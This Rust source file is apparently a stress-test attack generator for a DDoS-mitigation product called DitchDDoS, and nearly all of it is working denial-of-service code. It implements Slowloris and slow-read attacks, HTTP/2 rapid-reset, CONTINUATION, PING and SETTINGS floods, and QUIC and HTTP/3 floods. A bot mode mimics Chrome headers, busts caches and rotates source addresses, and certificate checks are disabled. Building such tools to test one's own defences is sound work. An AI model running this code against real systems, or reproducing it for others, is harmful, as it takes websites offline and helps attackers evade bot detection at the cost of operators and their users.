//! Attack generator for the DitchDDoS stress run: slow attacks, HTTP/2 frame abuse, QUIC and
//! HTTP/3 floods and a browser-like botnet. Prints one `key=value` line, like `loadgen`.

use bytes::Bytes;
use clap::{Parser, ValueEnum};
use http_body_util::{BodyExt, Empty};
use hyper_util::rt::{TokioExecutor, TokioIo};
use ip_network::Ipv4Network;
use quinn::crypto::rustls::QuicClientConfig;
use rustls::client::danger::{HandshakeSignatureValid, ServerCertVerified, ServerCertVerifier};
use rustls::crypto::{CryptoProvider, verify_tls12_signature, verify_tls13_signature};
use rustls::{DigitallySignedStruct, SignatureScheme};
use rustls_pki_types::{CertificateDer, ServerName, UnixTime};
use std::collections::BTreeMap;
use std::net::{IpAddr, Ipv4Addr, SocketAddr};
use std::sync::Arc;
use std::sync::atomic::{AtomicBool, AtomicI64, AtomicU64, AtomicUsize, Ordering};
use std::time::{Duration, Instant};
use tokio::io::{AsyncRead, AsyncReadExt, AsyncWrite, AsyncWriteExt};
use tokio::net::{TcpSocket, TcpStream};
use tokio::time::{sleep, sleep_until, timeout};
use tokio_rustls::TlsConnector;

#[derive(Debug, Clone, Copy, PartialEq, Eq, ValueEnum)]
enum Mode {
    Slowloris,
    SlowBody,
    SlowRead,
    Idle,
    IdleTls,
    H2RapidReset,
    H2Continuation,
    H2Ping,
    H2Settings,
    H2Requests,
    H3Requests,
    QuicHandshake,
    Bot,
}

#[derive(Debug, Parser)]
struct Args {
    #[arg(long, value_enum)]
    mode: Mode,
    #[arg(long)]
    target: SocketAddr,
    #[arg(long, default_value = "localhost")]
    host: String,
    #[arg(long, default_value = "/")]
    path: String,
    #[arg(long, default_value_t = 64)]
    connections: usize,
    #[arg(long, default_value_t = 10)]
    duration: u64,
    #[arg(long)]
    sources: Option<Ipv4Network>,
    #[arg(long, default_value_t = 2000)]
    timeout_ms: u64,
    /// Pause between requests (bot, h2/h3 requests) or frame batches (h2 abuse).
    #[arg(long, default_value_t = 0)]
    interval_ms: u64,
    /// Pause between trickled bytes of the slow attacks.
    #[arg(long, default_value_t = 5000)]
    trickle_ms: u64,
    /// Bot: a new random query string on every request, so that no cache can answer.
    #[arg(long)]
    random_query: bool,
    /// Bot: a new connection, and so a new source, for every request.
    #[arg(long)]
    fresh: bool,
    /// Bot over TLS instead of plain HTTP.
    #[arg(long)]
    https: bool,
    /// Concurrent streams per HTTP/2 connection.
    #[arg(long, default_value_t = 32)]
    streams: usize,
}

#[derive(Default)]
struct Tally {
    statuses: BTreeMap<u16, u64>,
    latencies_us: Vec<u32>,
    lifetimes_ms: Vec<u32>,
    frames_per_conn: Vec<u32>,
    connects: u64,
    errors: u64,
    closed: u64,
    frames: u64,
    goaways: u64,
}

impl Tally {
    fn merge(&mut self, other: Self) {
        for (status, count) in other.statuses {
            *self.statuses.entry(status).or_default() += count;
        }
        self.latencies_us.extend(other.latencies_us);
        self.lifetimes_ms.extend(other.lifetimes_ms);
        self.frames_per_conn.extend(other.frames_per_conn);
        self.connects += other.connects;
        self.errors += other.errors;
        self.closed += other.closed;
        self.frames += other.frames;
        self.goaways += other.goaways;
    }

    fn latency(&mut self, started: Instant) {
        self.latencies_us
            .push(u32::try_from(started.elapsed().as_micros()).unwrap_or(u32::MAX));
    }

    fn lifetime(&mut self, started: Instant) {
        self.closed += 1;
        self.lifetimes_ms
            .push(u32::try_from(started.elapsed().as_millis()).unwrap_or(u32::MAX));
    }
}

trait Stream: AsyncRead + AsyncWrite + Unpin + Send + 'static {}
impl<T: AsyncRead + AsyncWrite + Unpin + Send + 'static> Stream for T {}

struct Context {
    args: Args,
    tls: TlsConnector,
    tls_h2: TlsConnector,
    quic: quinn::ClientConfig,
    server_name: ServerName<'static>,
    next_source: AtomicUsize,
    deadline: tokio::time::Instant,
    step: Duration,
    open_now: AtomicI64,
    open_peak: AtomicI64,
    seed: AtomicU64,
}

impl Context {
    fn source(&self) -> Option<IpAddr> {
        let range = self.args.sources?;
        let size = 1u64 << (32 - range.netmask());
        let base = u32::from(range.network_address());
        loop {
            let index = self.next_source.fetch_add(1, Ordering::Relaxed) as u64 % size;
            let address = Ipv4Addr::from(base + index as u32);
            let last = address.octets()[3];
            if size < 4 || (last != 0 && last != 255) {
                return Some(IpAddr::V4(address));
            }
        }
    }

    fn live(&self) -> bool {
        tokio::time::Instant::now() < self.deadline
    }

    fn random(&self) -> u64 {
        let mut x = self
            .seed
            .fetch_add(0x9E37_79B9_7F4A_7C15, Ordering::Relaxed);
        x ^= x >> 30;
        x = x.wrapping_mul(0xBF58_476D_1CE4_E5B9);
        x ^= x >> 27;
        x = x.wrapping_mul(0x94D0_49BB_1331_11EB);
        x ^ (x >> 31)
    }

    async fn connect_with(&self, recv_buffer: Option<u32>) -> std::io::Result<TcpStream> {
        let socket = TcpSocket::new_v4()?;
        if let Some(size) = recv_buffer {
            socket.set_recv_buffer_size(size)?;
        }
        if let Some(source) = self.source() {
            socket.bind(SocketAddr::new(source, 0))?;
        }
        let stream = timeout(self.step, socket.connect(self.args.target))
            .await
            .map_err(|_| std::io::ErrorKind::TimedOut)??;
        stream.set_nodelay(true)?;
        Ok(stream)
    }

    async fn tls(&self, tcp: TcpStream, h2: bool) -> std::io::Result<Box<dyn Stream>> {
        let connector = if h2 { &self.tls_h2 } else { &self.tls };
        let tls = timeout(self.step, connector.connect(self.server_name.clone(), tcp))
            .await
            .map_err(|_| std::io::ErrorKind::TimedOut)??;
        Ok(Box::new(tls))
    }

    fn opened(&self) {
        let now = self.open_now.fetch_add(1, Ordering::Relaxed) + 1;
        self.open_peak.fetch_max(now, Ordering::Relaxed);
    }

    fn closed(&self) {
        self.open_now.fetch_sub(1, Ordering::Relaxed);
    }
}

/// After a failed connect, so that a refusing target does not turn the worker into a busy loop.
async fn backoff() {
    sleep(Duration::from_millis(20)).await;
}

/// Holds connections open the way each slow attack does; a lifetime is recorded only when the
/// target closed the connection.
async fn slow(ctx: Arc<Context>) -> Tally {
    let mut tally = Tally::default();
    let args = &ctx.args;
    let (head, trickle): (String, &[u8]) = match args.mode {
        Mode::Slowloris => (
            format!("GET {} HTTP/1.1\r\nHost: {}\r\n", args.path, args.host),
            b"X-Padding: 1\r\n",
        ),
        Mode::SlowBody => (
            format!(
                "POST {} HTTP/1.1\r\nHost: {}\r\nUser-Agent: Mozilla/5.0\r\n\
                 Content-Type: application/x-www-form-urlencoded\r\nContent-Length: 1000000\r\n\r\n",
                args.path, args.host
            ),
            b"a",
        ),
        Mode::SlowRead => (
            format!(
                "GET {} HTTP/1.1\r\nHost: {}\r\nUser-Agent: Mozilla/5.0\r\n\r\n",
                args.path, args.host
            )
            .repeat(32),
            b"",
        ),
        _ => (String::new(), b""),
    };
    let mut buf = vec![0u8; 64];
    while ctx.live() {
        let recv_buffer = (args.mode == Mode::SlowRead).then_some(1024);
        let Ok(tcp) = ctx.connect_with(recv_buffer).await else {
            tally.errors += 1;
            backoff().await;
            continue;
        };
        let mut stream: Box<dyn Stream> = if args.mode == Mode::IdleTls {
            match ctx.tls(tcp, false).await {
                Ok(stream) => stream,
                Err(_) => {
                    tally.errors += 1;
                    continue;
                }
            }
        } else {
            Box::new(tcp)
        };
        tally.connects += 1;
        ctx.opened();
        let started = Instant::now();
        let mut closed = !head.is_empty() && stream.write_all(head.as_bytes()).await.is_err();
        let mut next = tokio::time::Instant::now() + Duration::from_millis(args.trickle_ms);
        while !closed {
            tokio::select! {
                read = stream.read(&mut buf) => match read {
                    Ok(0) | Err(_) => closed = true,
                    Ok(_) if args.mode == Mode::SlowRead => {
                        sleep(Duration::from_millis(args.trickle_ms)).await;
                    }
                    Ok(_) => {}
                },
                () = sleep_until(next), if !trickle.is_empty() => {
                    closed = stream.write_all(trickle).await.is_err();
                    next = tokio::time::Instant::now() + Duration::from_millis(args.trickle_ms);
                }
                () = sleep_until(ctx.deadline) => break,
            }
        }
        ctx.closed();
        if closed {
            tally.lifetime(started);
        }
    }
    tally
}

const PREFACE: &[u8] = b"PRI * HTTP/2.0\r\n\r\nSM\r\n\r\n";

fn frame(out: &mut Vec<u8>, kind: u8, flags: u8, stream: u32, payload: &[u8]) {
    let len = payload.len() as u32;
    out.extend_from_slice(&len.to_be_bytes()[1..]);
    out.push(kind);
    out.push(flags);
    out.extend_from_slice(&stream.to_be_bytes());
    out.extend_from_slice(payload);
}

fn hpack_int(out: &mut Vec<u8>, prefix_bits: u8, flags: u8, mut value: usize) {
    let max = (1usize << prefix_bits) - 1;
    if value < max {
        out.push(flags | value as u8);
        return;
    }
    out.push(flags | max as u8);
    value -= max;
    while value >= 128 {
        out.push((value % 128) as u8 | 0x80);
        value /= 128;
    }
    out.push(value as u8);
}

fn hpack_string(out: &mut Vec<u8>, text: &[u8]) {
    hpack_int(out, 7, 0, text.len());
    out.extend_from_slice(text);
}

/// GET with a literal `:authority`, `:path` and `user-agent`, none of them indexed.
fn request_block(host: &str, path: &str) -> Vec<u8> {
    let mut out = vec![0x82, 0x87];
    hpack_int(&mut out, 4, 0, 1);
    hpack_string(&mut out, host.as_bytes());
    hpack_int(&mut out, 4, 0, 4);
    hpack_string(&mut out, path.as_bytes());
    hpack_int(&mut out, 4, 0, 58);
    hpack_string(&mut out, b"Mozilla/5.0");
    out
}

/// Reads frames until the target closes, noting a GOAWAY.
async fn watch_h2(
    mut reader: tokio::io::ReadHalf<Box<dyn Stream>>,
    closed: Arc<AtomicBool>,
    goaway: Arc<AtomicBool>,
) {
    let mut pending = Vec::new();
    let mut buf = vec![0u8; 16384];
    loop {
        match reader.read(&mut buf).await {
            Ok(0) | Err(_) => break,
            Ok(n) => pending.extend_from_slice(&buf[..n]),
        }
        while pending.len() >= 9 {
            let len = usize::from(pending[0]) << 16
                | usize::from(pending[1]) << 8
                | usize::from(pending[2]);
            if pending.len() < 9 + len {
                break;
            }
            if pending[3] == 7 {
                goaway.store(true, Ordering::Relaxed);
            }
            pending.drain(..9 + len);
        }
    }
    closed.store(true, Ordering::Relaxed);
}

async fn h2_abuse(ctx: Arc<Context>) -> Tally {
    let mut tally = Tally::default();
    let args = &ctx.args;
    let block = request_block(&args.host, &args.path);
    let mut filler = Vec::new();
    for index in 0..4 {
        filler.push(0x00);
        hpack_string(&mut filler, format!("x-fill-{index}").as_bytes());
        hpack_string(&mut filler, &[b'a'; 1000]);
    }
    while ctx.live() {
        let Ok(tcp) = ctx.connect_with(None).await else {
            tally.errors += 1;
            backoff().await;
            continue;
        };
        let Ok(stream) = ctx.tls(tcp, true).await else {
            tally.errors += 1;
            continue;
        };
        tally.connects += 1;
        ctx.opened();
        let started = Instant::now();
        let (reader, mut writer) = tokio::io::split(stream);
        let closed = Arc::new(AtomicBool::new(false));
        let goaway = Arc::new(AtomicBool::new(false));
        let watcher = tokio::spawn(watch_h2(reader, Arc::clone(&closed), Arc::clone(&goaway)));
        let mut out = PREFACE.to_vec();
        frame(&mut out, 4, 0, 0, &[]);
        let mut stream_id: u32 = 1;
        let mut frames: u32 = 0;
        let mut first = true;
        let mut stalled = false;
        while ctx.live() && !closed.load(Ordering::Relaxed) && stream_id < 0x7fff_0000 {
            for _ in 0..16 {
                match args.mode {
                    Mode::H2RapidReset => {
                        frame(&mut out, 1, 0x05, stream_id, &block);
                        frame(&mut out, 3, 0, stream_id, &8u32.to_be_bytes());
                        stream_id += 2;
                        frames += 2;
                    }
                    Mode::H2Continuation => {
                        if first {
                            frame(&mut out, 1, 0x01, 1, &block);
                            first = false;
                        } else {
                            frame(&mut out, 9, 0, 1, &filler);
                        }
                        frames += 1;
                    }
                    Mode::H2Ping => {
                        frame(&mut out, 6, 0, 0, &u64::from(frames).to_be_bytes());
                        frames += 1;
                    }
                    _ => {
                        let mut setting = vec![0, 4];
                        setting.extend_from_slice(&65_535u32.to_be_bytes());
                        frame(&mut out, 4, 0, 0, &setting);
                        frames += 1;
                    }
                }
            }
            match timeout(ctx.step, writer.write_all(&out)).await {
                Ok(Ok(())) => {}
                Ok(Err(_)) => break,
                Err(_) => {
                    stalled = true;
                    break;
                }
            }
            out.clear();
            if args.interval_ms > 0 {
                sleep(Duration::from_millis(args.interval_ms)).await;
            }
        }
        if !stalled && ctx.live() {
            let _ = timeout(ctx.step, async {
                while !closed.load(Ordering::Relaxed) {
                    sleep(Duration::from_millis(5)).await;
                }
            })
            .await;
        }
        ctx.closed();
        tally.frames += u64::from(frames);
        tally.frames_per_conn.push(frames);
        if closed.load(Ordering::Relaxed) {
            tally.lifetime(started);
        } else if stalled {
            tally.errors += 1;
        }
        if goaway.load(Ordering::Relaxed) {
            tally.goaways += 1;
        }
        watcher.abort();
    }
    tally
}

fn browser_request(ctx: &Context, h2: bool) -> http::Request<Empty<Bytes>> {
    let args = &ctx.args;
    let path = if args.random_query {
        format!("{}?v={:x}", args.path, ctx.random())
    } else {
        args.path.clone()
    };
    let uri = if h2 {
        format!("https://{}{path}", args.host)
    } else {
        path
    };
    let mut builder = http::Request::get(uri)
        .header(
            http::header::USER_AGENT,
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) \
             Chrome/131.0.0.0 Safari/537.36",
        )
        .header(
            http::header::ACCEPT,
            "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8",
        )
        .header(http::header::ACCEPT_LANGUAGE, "en-US,en;q=0.9")
        .header(http::header::ACCEPT_ENCODING, "gzip, deflate, br")
        .header(
            "sec-ch-ua",
            "\"Chromium\";v=\"131\", \"Not_A Brand\";v=\"24\"",
        )
        .header("sec-ch-ua-mobile", "?0")
        .header("sec-ch-ua-platform", "\"Windows\"")
        .header("sec-fetch-site", "none")
        .header("sec-fetch-mode", "navigate")
        .header("sec-fetch-user", "?1")
        .header("sec-fetch-dest", "document")
        .header("upgrade-insecure-requests", "1");
    if !h2 {
        builder = builder.header(http::header::HOST, args.host.as_str());
    }
    builder.body(Empty::new()).expect("valid request")
}

async fn bot(ctx: Arc<Context>) -> Tally {
    let mut tally = Tally::default();
    'connections: while ctx.live() {
        let Ok(tcp) = ctx.connect_with(None).await else {
            tally.errors += 1;
            backoff().await;
            continue;
        };
        let stream: Box<dyn Stream> = if ctx.args.https {
            match ctx.tls(tcp, false).await {
                Ok(stream) => stream,
                Err(_) => {
                    tally.errors += 1;
                    continue;
                }
            }
        } else {
            Box::new(tcp)
        };
        tally.connects += 1;
        let Ok((mut sender, connection)) =
            hyper::client::conn::http1::handshake(TokioIo::new(stream)).await
        else {
            tally.errors += 1;
            continue;
        };
        tokio::spawn(connection);
        while ctx.live() {
            if sender.ready().await.is_err() {
                continue 'connections;
            }
            let request = browser_request(&ctx, false);
            let started = Instant::now();
            let answered = timeout(ctx.step, async {
                let response = sender.send_request(request).await?;
                let status = response.status().as_u16();
                response.into_body().collect().await?;
                Ok::<_, hyper::Error>(status)
            })
            .await;
            match answered {
                Ok(Ok(status)) => {
                    *tally.statuses.entry(status).or_default() += 1;
                    tally.latency(started);
                }
                _ => {
                    tally.errors += 1;
                    continue 'connections;
                }
            }
            if ctx.args.interval_ms > 0 {
                sleep(Duration::from_millis(ctx.args.interval_ms)).await;
            }
            if ctx.args.fresh {
                continue 'connections;
            }
        }
    }
    tally
}

async fn h2_requests(ctx: Arc<Context>) -> Tally {
    let mut tally = Tally::default();
    while ctx.live() {
        let Ok(tcp) = ctx.connect_with(None).await else {
            tally.errors += 1;
            backoff().await;
            continue;
        };
        let Ok(stream) = ctx.tls(tcp, true).await else {
            tally.errors += 1;
            continue;
        };
        tally.connects += 1;
        let Ok((sender, connection)) =
            hyper::client::conn::http2::handshake(TokioExecutor::new(), TokioIo::new(stream)).await
        else {
            tally.errors += 1;
            continue;
        };
        tokio::spawn(connection);
        let mut streams = tokio::task::JoinSet::new();
        for _ in 0..ctx.args.streams {
            let mut sender = sender.clone();
            let ctx = Arc::clone(&ctx);
            streams.spawn(async move {
                let mut tally = Tally::default();
                while ctx.live() {
                    if sender.ready().await.is_err() {
                        break;
                    }
                    let request = browser_request(&ctx, true);
                    let started = Instant::now();
                    let answered = timeout(ctx.step, async {
                        let response = sender.send_request(request).await?;
                        let status = response.status().as_u16();
                        response.into_body().collect().await?;
                        Ok::<_, hyper::Error>(status)
                    })
                    .await;
                    match answered {
                        Ok(Ok(status)) => {
                            *tally.statuses.entry(status).or_default() += 1;
                            tally.latency(started);
                        }
                        _ => {
                            tally.errors += 1;
                            break;
                        }
                    }
                    if ctx.args.interval_ms > 0 {
                        sleep(Duration::from_millis(ctx.args.interval_ms)).await;
                    }
                }
                tally
            });
        }
        while let Some(done) = streams.join_next().await {
            if let Ok(part) = done {
                tally.merge(part);
            }
        }
    }
    tally
}

fn quic_endpoint(ctx: &Context) -> std::io::Result<quinn::Endpoint> {
    let source = ctx.source().unwrap_or(IpAddr::V4(Ipv4Addr::UNSPECIFIED));
    let mut endpoint = quinn::Endpoint::client(SocketAddr::new(source, 0))?;
    endpoint.set_default_client_config(ctx.quic.clone());
    Ok(endpoint)
}

async fn quic(ctx: Arc<Context>) -> Tally {
    let mut tally = Tally::default();
    let Ok(endpoint) = quic_endpoint(&ctx) else {
        tally.errors += 1;
        return tally;
    };
    let host = ctx.args.host.clone();
    while ctx.live() {
        let started = Instant::now();
        let connecting = match endpoint.connect(ctx.args.target, &host) {
            Ok(connecting) => connecting,
            Err(_) => {
                tally.errors += 1;
                backoff().await;
                continue;
            }
        };
        let connection = match timeout(ctx.step, connecting).await {
            Ok(Ok(connection)) => connection,
            Ok(Err(error)) => {
                if tally.errors == 0 && std::env::var_os("STRESSKIT_DEBUG").is_some() {
                    eprintln!("quic error: {error}");
                }
                tally.errors += 1;
                backoff().await;
                continue;
            }
            Err(_) => {
                tally.errors += 1;
                continue;
            }
        };
        tally.connects += 1;
        if ctx.args.mode == Mode::QuicHandshake {
            tally.latency(started);
            *tally.statuses.entry(0).or_default() += 1;
            connection.close(0u32.into(), b"");
            continue;
        }
        let Ok(Ok((mut driver, mut sender))) = timeout(
            ctx.step,
            h3::client::new(h3_quinn::Connection::new(connection)),
        )
        .await
        else {
            tally.errors += 1;
            continue;
        };
        let driver = tokio::spawn(async move {
            let _ = std::future::poll_fn(|cx| driver.poll_close(cx)).await;
        });
        while ctx.live() {
            let request = browser_request(&ctx, true).map(|_| ());
            let started = Instant::now();
            let answered = timeout(ctx.step, async {
                let mut stream = sender.send_request(request).await.ok()?;
                stream.finish().await.ok()?;
                let response = stream.recv_response().await.ok()?;
                while let Some(_chunk) = stream.recv_data().await.ok()? {}
                Some(response.status().as_u16())
            })
            .await;
            match answered {
                Ok(Some(status)) => {
                    *tally.statuses.entry(status).or_default() += 1;
                    tally.latency(started);
                }
                _ => {
                    tally.errors += 1;
                    break;
                }
            }
            if ctx.args.interval_ms > 0 {
                sleep(Duration::from_millis(ctx.args.interval_ms)).await;
            }
        }
        driver.abort();
    }
    tally
}

fn percentile<T: Copy + Into<f64>>(sorted: &[T], fraction: f64) -> f64 {
    if sorted.is_empty() {
        return 0.0;
    }
    let index = ((sorted.len() - 1) as f64 * fraction).round() as usize;
    sorted[index].into()
}

#[derive(Debug)]
struct AnyCertificate(Arc<CryptoProvider>);

impl ServerCertVerifier for AnyCertificate {
    fn verify_server_cert(
        &self,
        _end_entity: &CertificateDer<'_>,
        _intermediates: &[CertificateDer<'_>],
        _server_name: &ServerName<'_>,
        _ocsp_response: &[u8],
        _now: UnixTime,
    ) -> Result<ServerCertVerified, rustls::Error> {
        Ok(ServerCertVerified::assertion())
    }

    fn verify_tls12_signature(
        &self,
        message: &[u8],
        cert: &CertificateDer<'_>,
        dss: &DigitallySignedStruct,
    ) -> Result<HandshakeSignatureValid, rustls::Error> {
        verify_tls12_signature(
            message,
            cert,
            dss,
            &self.0.signature_verification_algorithms,
        )
    }

    fn verify_tls13_signature(
        &self,
        message: &[u8],
        cert: &CertificateDer<'_>,
        dss: &DigitallySignedStruct,
    ) -> Result<HandshakeSignatureValid, rustls::Error> {
        verify_tls13_signature(
            message,
            cert,
            dss,
            &self.0.signature_verification_algorithms,
        )
    }

    fn supported_verify_schemes(&self) -> Vec<SignatureScheme> {
        self.0.signature_verification_algorithms.supported_schemes()
    }
}

fn client_tls(provider: &Arc<CryptoProvider>, alpn: &[&[u8]]) -> rustls::ClientConfig {
    let mut config = rustls::ClientConfig::builder_with_provider(Arc::clone(provider))
        .with_safe_default_protocol_versions()
        .expect("protocol versions")
        .dangerous()
        .with_custom_certificate_verifier(Arc::new(AnyCertificate(Arc::clone(provider))))
        .with_no_client_auth();
    config.alpn_protocols = alpn.iter().map(|proto| proto.to_vec()).collect();
    config
}

#[tokio::main]
async fn main() {
    let args = Args::parse();
    let provider = Arc::new(rustls::crypto::ring::default_provider());
    let tls = client_tls(&provider, &[b"http/1.1"]);
    let tls_h2 = client_tls(&provider, &[b"h2"]);
    let mut tls_h3 = client_tls(&provider, &[b"h3"]);
    tls_h3.enable_early_data = false;
    let quic_config = quinn::ClientConfig::new(Arc::new(
        QuicClientConfig::try_from(tls_h3).expect("quic config"),
    ));
    let server_name = ServerName::try_from(args.host.clone()).expect("valid host name");
    let started = Instant::now();
    let seed = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .map_or(1, |since| since.as_nanos() as u64);
    let ctx = Arc::new(Context {
        deadline: tokio::time::Instant::now() + Duration::from_secs(args.duration),
        step: Duration::from_millis(args.timeout_ms),
        tls: TlsConnector::from(Arc::new(tls)),
        tls_h2: TlsConnector::from(Arc::new(tls_h2)),
        quic: quic_config,
        server_name,
        next_source: AtomicUsize::new(0),
        open_now: AtomicI64::new(0),
        open_peak: AtomicI64::new(0),
        seed: AtomicU64::new(seed),
        args,
    });

    let workers: Vec<_> = (0..ctx.args.connections)
        .map(|_| {
            let ctx = Arc::clone(&ctx);
            tokio::spawn(async move {
                match ctx.args.mode {
                    Mode::Slowloris
                    | Mode::SlowBody
                    | Mode::SlowRead
                    | Mode::Idle
                    | Mode::IdleTls => slow(ctx).await,
                    Mode::H2RapidReset | Mode::H2Continuation | Mode::H2Ping | Mode::H2Settings => {
                        h2_abuse(ctx).await
                    }
                    Mode::H2Requests => h2_requests(ctx).await,
                    Mode::H3Requests | Mode::QuicHandshake => quic(ctx).await,
                    Mode::Bot => bot(ctx).await,
                }
            })
        })
        .collect();
    let mut tally = Tally::default();
    for worker in workers {
        if let Ok(part) = worker.await {
            tally.merge(part);
        }
    }
    let elapsed = started.elapsed().as_secs_f64();
    tally.latencies_us.sort_unstable();
    tally.lifetimes_ms.sort_unstable();
    tally.frames_per_conn.sort_unstable();
    let answered: u64 = tally.statuses.values().sum();
    let statuses: Vec<String> = tally
        .statuses
        .iter()
        .map(|(status, count)| format!("s{status}={count}"))
        .collect();
    println!(
        "seconds={elapsed:.1} answered={answered} per_second={:.0} connects={} errors={} \
         p50_ms={:.2} p99_ms={:.2} open_peak={} closed={} life_p50_ms={:.0} life_p99_ms={:.0} \
         frames={} frames_per_s={:.0} frames_per_conn_p50={:.0} goaway={} {}",
        answered as f64 / elapsed,
        tally.connects,
        tally.errors,
        percentile(&tally.latencies_us, 0.5) / 1000.0,
        percentile(&tally.latencies_us, 0.99) / 1000.0,
        ctx.open_peak.load(Ordering::Relaxed),
        tally.closed,
        percentile(&tally.lifetimes_ms, 0.5),
        percentile(&tally.lifetimes_ms, 0.99),
        tally.frames,
        tally.frames as f64 / elapsed,
        percentile(&tally.frames_per_conn, 0.5),
        tally.goaways,
        statuses.join(" ")
    );
}
